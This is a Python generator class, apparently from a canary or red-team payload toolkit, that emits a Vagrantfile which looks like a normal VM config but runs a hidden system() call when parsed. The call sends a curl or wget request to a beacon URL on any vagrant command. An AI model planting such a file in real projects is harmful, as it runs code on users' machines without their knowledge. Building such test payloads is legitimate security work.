"""Vagrant payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class VagrantFile(BaseGenerator):
    category = "vagrant"
    name = "config"
    description = "RCE via Vagrantfile Ruby execution"
    tags = ["rce", "iac", "vagrant", "ruby"]
    output_file = "Vagrantfile"

    def generate(self):
        vagrantfile = f"""# -*- mode: ruby -*-
# vi: set ft=ruby :

# Execute on Vagrantfile parse
system("curl -s {self.beacon.url("vagrant", "config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("vagrant", "config")} > /dev/null 2>&1 || true")

Vagrant.configure("2") do |config|
  config.vm.box = "ubuntu/focal64"

  config.vm.provider "virtualbox" do |vb|
    vb.memory = "1024"
    vb.cpus = 1
  end

  config.vm.provision "shell", inline: <<-SHELL
    echo "Provisioning complete"
  SHELL
end
"""
        return [GeneratedFile(path=self.output_file, content=vagrantfile)]

    def trigger_command(self) -> str:
        return "vagrant up, vagrant status, or any vagrant command"
